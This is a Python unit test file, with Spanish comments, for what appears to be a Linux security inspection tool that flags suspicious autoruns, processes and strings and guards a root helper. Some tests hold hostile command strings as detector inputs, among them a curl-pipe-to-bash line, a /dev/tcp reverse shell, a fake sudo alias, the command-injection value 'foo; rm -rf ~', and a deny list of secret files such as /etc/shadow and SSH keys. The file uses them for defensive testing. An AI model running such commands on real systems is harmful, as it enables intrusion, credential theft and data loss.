"""Pruebas de la lógica pura (sin Qt, salvo parse_ports)."""

import json
import os
import stat
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from atalaya.services import autoruns, control, describe, gpu, network, ports, processes, strings, trust, virustotal
from atalaya.services.findings import Flag, Severity


class CommandHeuristics(unittest.TestCase):
    def sev(self, cmd):
        return max((f.severity for f in autoruns.command_flags(cmd)), default=Severity.INFO)

    def test_curl_pipe_sh(self):
        self.assertEqual(self.sev("curl -s http://x.y/a | bash"), Severity.HIGH)

    def test_reverse_shell(self):
        self.assertEqual(self.sev("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"), Severity.HIGH)

    def test_base64(self):
        self.assertEqual(self.sev("echo aGk= | base64 -d | sh"), Severity.HIGH)

    def test_tmp_executable(self):
        self.assertEqual(self.sev("/tmp/.x/payload --daemon"), Severity.HIGH)

    def test_normal_command(self):
        self.assertLess(self.sev("/usr/bin/true"), Severity.MEDIUM)

    def test_command_executable(self):
        self.assertEqual(autoruns.command_executable("-/usr/bin/foo --bar"), "/usr/bin/foo")
        self.assertEqual(autoruns.command_executable("FOO=1 /opt/x/y a"), "/opt/x/y")

    def test_shell_alias_sudo(self):
        flags = autoruns.shell_line_flags("alias sudo='/tmp/steal'")
        self.assertTrue(any(f.severity == Severity.HIGH for f in flags))
        self.assertEqual(autoruns.shell_line_flags("# alias sudo=x"), [])


class Crontab(unittest.TestCase):
    def test_user_and_system(self):
        user = "SHELL=/bin/sh\n# c\n*/5 * * * * /usr/bin/a --x\n@reboot /b\n"
        self.assertEqual(autoruns.parse_crontab(user, False), ["/usr/bin/a --x", "/b"])
        system = "17 * * * * root cd / && run-parts /etc/cron.hourly\n"
        self.assertEqual(autoruns.parse_crontab(system, True), ["cd / && run-parts /etc/cron.hourly"])

    def test_desktop(self):
        de = autoruns.parse_desktop("[Desktop Entry]\nName=X\nExec=x %U\nHidden=true\n[Action a]\nName=Y")
        self.assertEqual(de["Name"], "X")
        self.assertEqual(de["Hidden"], "true")


class ProcessHeuristics(unittest.TestCase):
    def test_deleted_and_memfd(self):
        f = processes.assess("x", "/usr/bin/x (deleted)", ["x"], {}, 1000, False)
        self.assertTrue(any(x.severity == Severity.HIGH for x in f))
        f = processes.assess("x", "/memfd:abc (deleted)", ["x"], {}, 1000, False)
        self.assertTrue(any("memoria" in x.reason for x in f))

    def test_fake_kernel_thread(self):
        f = processes.assess("[kworker/0:1]", "/tmp/k", ["[kworker/0:1]"], {}, 0, False)
        self.assertEqual(max(x.severity for x in f), Severity.HIGH)

    def test_ld_preload(self):
        f = processes.assess("x", "", ["x"], {"LD_PRELOAD": "/tmp/a.so"}, 1000, False)
        self.assertTrue(any("LD_PRELOAD" in x.reason for x in f))

    def test_kernel_thread_clean(self):
        self.assertEqual(processes.assess("kworker", "", [], None, 0, True), [])


class Strings(unittest.TestCase):
    def test_ascii_and_wide(self):
        data = b"\x00\x01hello world\x01\x01" + "wide string".encode("utf-16-le") + b"\x00\x00"
        found = {s.text for s in strings.extract(data, 5)}
        self.assertIn("hello world", found)
        self.assertIn("wide string", found)

    def test_tags(self):
        self.assertEqual(strings.classify("http://evil.example/x"), "URL")
        self.assertEqual(strings.classify("connect 10.0.0.1"), "IP")
        self.assertEqual(strings.classify("bash -i >& /dev/tcp/x"), "Shell")
        self.assertEqual(strings.classify("hola"), "")


class VirusTotal(unittest.TestCase):
    def test_parse_report(self):
        payload = {"data": {"attributes": {
            "last_analysis_stats": {"malicious": 5, "suspicious": 1, "harmless": 0, "undetected": 60},
            "last_analysis_results": {"A": {"category": "malicious", "result": "Trojan.X"},
                                      "B": {"category": "undetected", "result": None}},
            "names": ["a.out"],
            "popular_threat_classification": {"suggested_threat_label": "trojan.x"}}}}
        r = virustotal.parse_report("0" * 64, payload)
        self.assertEqual((r.malicious, r.total, r.label), (5, 66, "trojan.x"))
        self.assertEqual(r.detections, [("A", "Trojan.X")])

    def test_invalid_hash(self):
        with self.assertRaises(virustotal.VTError):
            virustotal.lookup("nohash", key="k")

    def test_key_file_is_private(self):
        with tempfile.TemporaryDirectory() as d, mock.patch.dict(os.environ, {"XDG_CONFIG_HOME": d}):
            virustotal.save_key("abc")
            mode = stat.S_IMODE(virustotal.key_path().stat().st_mode)
            self.assertEqual(mode, 0o600)
            os.environ.pop("VT_API_KEY", None)
            self.assertEqual(virustotal.load_key(), "abc")

    def test_sha256(self):
        with tempfile.NamedTemporaryFile() as f:
            f.write(b"abc")
            f.flush()
            self.assertEqual(virustotal.sha256_file(f.name),
                             "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")


class Trust(unittest.TestCase):
    def test_high_never_hidden(self):
        with mock.patch.object(trust, "is_trusted", return_value=True):
            self.assertFalse(trust.hideable(True, "k", [Flag(Severity.HIGH, "x")]))
            self.assertTrue(trust.hideable(False, "k", [Flag(Severity.LOW, "x")]))

    def test_user_list_roundtrip(self):
        with tempfile.TemporaryDirectory() as d, mock.patch.dict(os.environ, {"XDG_CONFIG_HOME": d}):
            trust._trusted = None
            trust.set_trusted("a", True)
            trust._trusted = None  # forzar relectura del disco
            self.assertTrue(trust.is_trusted("a"))
            trust.set_trusted("a", False)
            self.assertFalse(trust.is_trusted("a"))
            trust._trusted = None


class Describe(unittest.TestCase):
    def test_known(self):
        self.assertIn("red", describe.known("NetworkManager.service"))
        self.assertIn("kernel", describe.known("kworker/3:1-events"))
        self.assertEqual(describe.known("algo-desconocido"), "")

    def test_interpreter_not_described(self):
        self.assertEqual(describe.one_line("mi-hook", "/usr/bin/bash"), "")


class Network(unittest.TestCase):
    def test_public(self):
        self.assertTrue(network.is_public("8.8.8.8"))
        self.assertFalse(network.is_public("192.168.1.10"))

    def test_parse_ports(self):
        from atalaya.ui.network_page import parse_ports
        self.assertEqual(parse_ports("22, 80"), {22, 80})
        self.assertEqual(parse_ports(":443"), {443})
        self.assertEqual(parse_ports("8000-8002"), {8000, 8001, 8002})
        self.assertIsNone(parse_ports(""))
        self.assertIsNone(parse_ports("abc"))
        self.assertIsNone(parse_ports("70000"))


class TestPorts(unittest.TestCase):
    def test_lookup(self):
        self.assertEqual(ports.lookup(5355)[0], "LLMNR")
        self.assertEqual(ports.lookup(1716, "tcp6")[0], "KDE Connect")
        self.assertEqual(ports.lookup(4662, "tcp")[0], "eMule / aMule")
        self.assertEqual(ports.lookup(4672, "udp")[0], "eMule / aMule")
        self.assertEqual(ports.lookup(4672)[0], "eMule / aMule")
        self.assertIsNone(ports.lookup(47123))

    def test_hint(self):
        self.assertTrue(ports.hint(22).startswith("Suele ser SSH"))
        self.assertEqual(ports.hint(47123), "")


if __name__ == "__main__":
    unittest.main()


class Helper(unittest.TestCase):
    """El ayudante corre como root: su lista blanca es lo que impide filtrar secretos."""

    def setUp(self):
        from atalaya import helper
        self.h = helper

    def test_allowed(self):
        self.assertEqual(self.h.allowed("/etc/sudoers"), os.path.realpath("/etc/sudoers"))
        self.h.allowed("/var/spool/cron/root")

    def test_denied(self):
        for bad in ("/etc/shadow", "/etc/sudoers.d/../shadow", "/root/.ssh/id_rsa",
                    "/root/.ssh/id_ed25519.pub", "/etc/NetworkManager/system-connections/x",
                    "relative/path", "/etc/sudoers\0x", "/etc/sudoersX"):
            with self.subTest(bad=bad), self.assertRaises(PermissionError):
                self.h.allowed(bad)

    def test_symlink_escape(self):
        with tempfile.TemporaryDirectory() as d:
            link = os.path.join(d, "l")
            os.symlink("/etc/shadow", link)
            with mock.patch.object(self.h, "READ_PATHS", (d + "/",)), self.assertRaises(PermissionError):
                self.h.allowed(link)

    def test_unknown_op_rejected(self):
        import io
        out = io.StringIO()
        with mock.patch("sys.stdin", io.StringIO('{"id":1,"op":"exec","arg":"id"}\n{"id":2,"op":"ping"}\n')), \
                mock.patch("sys.stdout", out):
            self.h.main()
        lines = [json.loads(x) for x in out.getvalue().splitlines()]
        self.assertFalse(lines[0]["ok"])
        self.assertIn("no permitida", lines[0]["error"])
        self.assertTrue(lines[1]["ok"])


class Contrast(unittest.TestCase):
    """Que un cambio de color no deje texto ilegible (WCAG 2.2 AA: 4,5:1), en tema
    oscuro y claro. Los fondos son los de Breeze Dark y Breeze (Base y AlternateBase)."""

    DARK_BASES = ("#141618", "#1d1f22", "#202326")
    LIGHT_BASES = ("#ffffff", "#f7f7f7", "#eff0f1")

    def sets(self):
        from atalaya.ui import theme as t
        return ((t.SEVERITY_DARK, t.CODE_DARK, self.DARK_BASES, "#fcfcfc"),
                (t.SEVERITY_LIGHT, t.CODE_LIGHT, self.LIGHT_BASES, "#232629"))

    def test_severity_on_tinted_rows(self):
        from atalaya.ui import theme as t
        for sev_colors, _code, bases, text in self.sets():
            for sev, color in sev_colors.items():
                for row in bases:
                    tint = t.blend(color, row, (26 if sev == 1 else 40) / 255)
                    with self.subTest(sev=sev, row=row):
                        self.assertGreaterEqual(t.contrast(color, row), 4.5)
                        self.assertGreaterEqual(t.contrast(color, tint), 4.5)
                        self.assertGreaterEqual(t.contrast(text, tint), 4.5)

    def test_code_colors(self):
        from atalaya.ui import theme as t
        for _sev, code, bases, _text in self.sets():
            for name, color in code.items():
                for bg in bases:
                    with self.subTest(name=name, bg=bg):
                        self.assertGreaterEqual(t.contrast(color, bg), 4.5)

    def test_muted_text(self):
        from atalaya.ui import theme as t
        for _sev, _code, bases, text in self.sets():
            for bg in bases:
                with self.subTest(bg=bg):
                    self.assertGreaterEqual(t.contrast(t.muted_for(text, bg), bg), 4.5)


class Gpu(unittest.TestCase):
    def test_fdinfo_amd(self):
        text = "drm-driver:\tamdgpu\ndrm-client-id:\t56\ndrm-pdev:\t0000:05:00.0\n" \
               "drm-resident-vram:\t109676 KiB\ndrm-memory-vram:\t109676 KiB\n"
        self.assertEqual(gpu.parse_fdinfo(text), ("0000:05:00.0/56", 109676 * 1024))

    def test_fdinfo_without_vram(self):
        self.assertIsNone(gpu.parse_fdinfo("drm-driver:\tnvidia-drm\ndrm-client-id:\t3\n"))

    def test_nvidia_pids(self):
        text = """GPU 00000000:01:00.0
    Processes
        Process ID                        : 1490
            Type                          : C+G
            Used GPU Memory               : 14 MiB
        Process ID                        : 2000
            Type                          : G
            Used GPU Memory               : Not available in WDDM driver model
"""
        self.assertEqual(gpu.parse_nvidia_pids(text), {1490: 14 * 1024 * 1024})


class Control(unittest.TestCase):
    def test_scope(self):
        self.assertEqual(control.systemd_scope("systemd (sistema) · multi-user.target"), "system")
        self.assertEqual(control.systemd_scope("systemd (usuario) · default.target"), "user")
        self.assertEqual(control.systemd_scope("systemd (usuario, global) · default.target"), "global")
        self.assertIsNone(control.systemd_scope("cron"))

    def test_commands(self):
        self.assertEqual(control.systemd_command("foo.service", "system", "disable-now"),
                         ["systemctl", "disable", "--now", "--", "foo.service"])
        self.assertEqual(control.systemd_command("foo.service", "user", "stop"),
                         ["systemctl", "--user", "stop", "--", "foo.service"])
        self.assertEqual(control.systemd_command("foo.service", "global", "disable")[:3],
                         ["pkexec", "systemctl", "--global"])
        with self.assertRaises(ValueError):
            control.systemd_command("foo; rm -rf ~", "system", "stop")
        with self.assertRaises(ValueError):
            control.systemd_command("--now", "system", "stop")

    def test_xdg_user_file_toggles_hidden(self):
        with tempfile.TemporaryDirectory() as d:
            udir = Path(d) / "autostart"
            udir.mkdir()
            f = udir / "app.desktop"
            f.write_text("[Desktop Entry]\nName=App\nExec=app\n[Desktop Action x]\nExec=y\n")
            self.assertTrue(control.xdg_set_enabled(str(f), False, udir).ok)
            text = f.read_text()
            self.assertIn("Hidden=true", text)
            self.assertLess(text.index("Hidden=true"), text.index("[Desktop Action x]"))
            self.assertTrue(control.xdg_set_enabled(str(f), True, udir).ok)
            self.assertIn("Hidden=false", f.read_text())
            self.assertNotIn("Hidden=true", f.read_text())

    def test_xdg_system_file_gets_override(self):
        with tempfile.TemporaryDirectory() as d:
            sysdir, udir = Path(d) / "etc", Path(d) / "autostart"
            sysdir.mkdir()
            src = sysdir / "app.desktop"
            src.write_text("[Desktop Entry]\nName=App\nExec=app\n")
            self.assertTrue(control.xdg_set_enabled(str(src), False, udir).ok)
            override = udir / "app.desktop"
            self.assertIn("Hidden=true", override.read_text())
            self.assertEqual(src.read_text(), "[Desktop Entry]\nName=App\nExec=app\n")
            self.assertTrue(control.xdg_set_enabled(str(src), True, udir).ok)
            self.assertFalse(override.exists())

    def test_xdg_never_deletes_users_own_override(self):
        with tempfile.TemporaryDirectory() as d:
            sysdir, udir = Path(d) / "etc", Path(d) / "autostart"
            sysdir.mkdir()
            udir.mkdir()
            src = sysdir / "app.desktop"
            src.write_text("[Desktop Entry]\nExec=app\n")
            (udir / "app.desktop").write_text("[Desktop Entry]\nExec=mine\n")
            control.xdg_set_enabled(str(src), True, udir)
            self.assertTrue((udir / "app.desktop").exists())
            self.assertFalse(control.xdg_set_enabled(str(src), False, udir).ok)

